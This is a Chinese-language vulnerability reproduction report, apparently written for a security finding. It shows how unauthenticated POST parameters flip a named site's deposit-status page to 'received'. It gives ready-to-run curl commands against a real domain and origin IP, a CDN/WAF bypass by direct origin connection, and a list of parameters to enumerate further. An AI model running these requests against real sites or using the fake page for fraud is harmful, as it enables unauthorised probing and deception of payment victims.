# 未认证参数翻转「存款已收到 / 未收到」状态页（展示层）

## 0. 结论
- 入口：`GET /?a=return_fails`（单入口 `?a=` 分发的 PHP 支付/入金回调结果页）
- 机制：请求参数被并入模板变量域，模板条件形如
  `{if $process eq 'yes' || $m_status eq 'success'}` → 渲染「已收到」，
  否则渲染「未收到」。
- 未认证单个 POST 参数即可翻转文案。
- **仅展示层**：无 302、无鉴权 Cookie、无入账记录/金额回显 → 不构成入账原语。

## 1. 前置条件
- 目标可达，无需任何账号 / 会话 / Token。
- 目标前置 CDN/WAF（本例为 Hostinger hcdn）会改写/拦截 Host → 必须直连源站 IP 并显式 `Host:`。
- 本机有 HTTP 代理时一律 `--noproxy '*'`（requests 用 `proxies=None`），否则拿到代理页/边缘页造成假阴性。

变量：
```
TARGET=primecapassets.com
IP=5.183.10.182          # 源站，实测值；换目标时自行解析
C="curl -sS --noproxy '*' -k --resolve $TARGET:443:$IP -H \"Host: $TARGET\""
```

## 2. 三步复现

### step 1 基线（必做）
```
curl -sS --noproxy '*' -k -D rf_base.hdr -o rf_base.html \
  --resolve primecapassets.com:443:5.183.10.182 \
  -H 'Host: primecapassets.com' \
  'https://primecapassets.com/?a=return_fails'
md5sum rf_base.html; wc -c < rf_base.html
grep -o 'We have not received your deposit[^<]*' rf_base.html
```
实测：`HTTP 200 / 13651B / md5 55ef4d88bf19e28828fec49a765b1304`
正文字面：`We have not received your deposit. Please try again.`

### step 2 翻转 A：`process=yes`
```
curl -sS --noproxy '*' -k -D rf_p_yes.hdr -o rf_p_yes.html \
  --resolve primecapassets.com:443:5.183.10.182 \
  -H 'Host: primecapassets.com' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'process=yes' \
  'https://primecapassets.com/?a=return_fails'
```
实测：`HTTP 200 / 13640B / md5 61c538a09edd14569db34f2022da50b6`
正文：`We have received your deposit. Thank you!`

### step 3 翻转 B：`m_status=success`（证明 `||` 第二子句独立成立）
```
curl -sS --noproxy '*' -k -D rf_m_succ.hdr -o rf_m_succ.html \
  --resolve primecapassets.com:443:5.183.10.182 \
  -H 'Host: primecapassets.com' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'm_status=success' \
  'https://primecapassets.com/?a=return_fails'
```
实测：与 step 2 **同一 md5 61c538a0…**、同一文案。

## 3. 判据（四条全中才算成立）
1. 三步均 `HTTP 200`，正文状态句在 step2/3 翻转。
2. step2 与 step3 的 md5 互相一致、且都与基线不同。
3. 两发 POST 中 `grep -c '^Location:'` 均为 **0**（不会 302 到真实订单）；
   `Set-Cookie` 只有 `CameFrom=deleted` + 一个新的匿名 `PHPSESSID`（HttpOnly/Secure），
   **没有**任何鉴权 Cookie 下发。
4. 归一化 diff 后唯一差异是状态句：
```
norm() { sed -E 's/(name="(form_id|form_token)" value=")[^"]*/\1X/g;
                s/PHPSESSID=[A-Za-z0-9]+/PHPSESSID=X/g;
                s/[0-9]{4}-[0-9]{2}-[0-9]{2}[ T][0-9:]+/TS/g' "$1"; }
diff <(norm rf_base.html) <(norm rf_p_yes.html)
```
实测只差第 352 行一句话；**没有** deposit 明细行、**没有**金额字段。

## 4. 参数枚举清单
同一 handler 大概率还有其它可控展示分支，逐个单发 + 单独 diff：
`process=1|true|yes`、`m_status=1|true|success|fail|pending|error`、
`status=`、`result=`、`paid=1`。

## 5. 失败常见原因
- 走代理/代理池 → 全是 CDN 边缘页或 403，md5 整齐一致，最容易误判。
- 未固定 `Host` → 边缘按 Host 路由到别处，回显不是目标应用。
- 只发一次 POST 就下结论 → 无法区分“参数翻转”和“每次请求随机文案”，必须基线 + 两发三点比对。
- 未做归一化 → `form_token`/时间戳噪声淹没真实差异，误报“无差异”。

## 6. 定性边界（写报告必须带）
展示层翻转，非入账原语：无 302、无 DB 写入证据、无金额/记录回显、无鉴权 Cookie。
实际危害 = 未认证伪造「存款已收到」页面截图，用于对客服/第三方作诈骗佐证；
附带价值 = 证明该 handler 存在 `请求参数 → 模板变量` 污染通道，可继续找同族 handler 是否有回显型/更敏感分支。
